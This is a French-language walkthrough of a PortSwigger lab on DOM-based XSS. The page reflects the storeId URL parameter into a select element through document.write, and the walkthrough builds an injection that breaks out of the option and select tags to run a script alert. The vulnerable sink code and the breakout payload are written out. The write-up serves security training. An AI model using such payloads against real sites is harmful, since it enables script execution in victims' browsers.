---
icon: code
---

# XSS DOM avec document.write à l’intérieur d’un select

### DOM XSS in document.write sink using source location.search inside a select element

{% embed url="https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-document-write-sink-inside-select-element" %}

<figure><img src="../../.gitbook/assets/{0535C86B-0FED-496A-9F37-4E188329FB70}.png" alt=""><figcaption></figcaption></figure>

Le code suivant génère dynamiquement un menu déroulant `<select>` avec différentes villes, et sélectionne celle qui est transmise dans le paramètre **storeId** de l’URL :

```javascript
var stores = ["London", "Paris", "Milan"];
var store = (new URLSearchParams(window.location.search)).get("storeId");

document.write('<select name="storeId">');

if (store) {
  document.write('<option selected>' + store + "</option>");
}

for (var i = 0; i < stores.length; i++) {
  if (stores[i] === store) {
    continue;
  }
  document.write("<option>" + stores[i] + "</option>");
}

document.write("</select>");
```

Exemple avec le paramètre :

```
product?productId=2&storeId=Jordan
```

* Cela ajoute une nouvelle option dans la liste déroulante.

<figure><img src="../../.gitbook/assets/{D5002999-18C6-433A-A692-EF6E936624DF}.png" alt=""><figcaption></figcaption></figure>

En fermant manuellement la balise `<option>` :

```javascript
</option>Jordan
```

on peut également fermer le `<select>` :

```javascript
</option></select>Jordan
```

<figure><img src="../../.gitbook/assets/{57F4476D-25D5-4A6C-8B7B-A94EE35BD0A9}.png" alt=""><figcaption></figcaption></figure>

Injection finale permettant d’exécuter du JavaScript :

```javascript
</option></select><script>alert(0)</script>
```

<figure><img src="../../.gitbook/assets/{02BAA283-C850-4AD3-BD5F-19C45D8B98F3}.png" alt=""><figcaption></figcaption></figure>
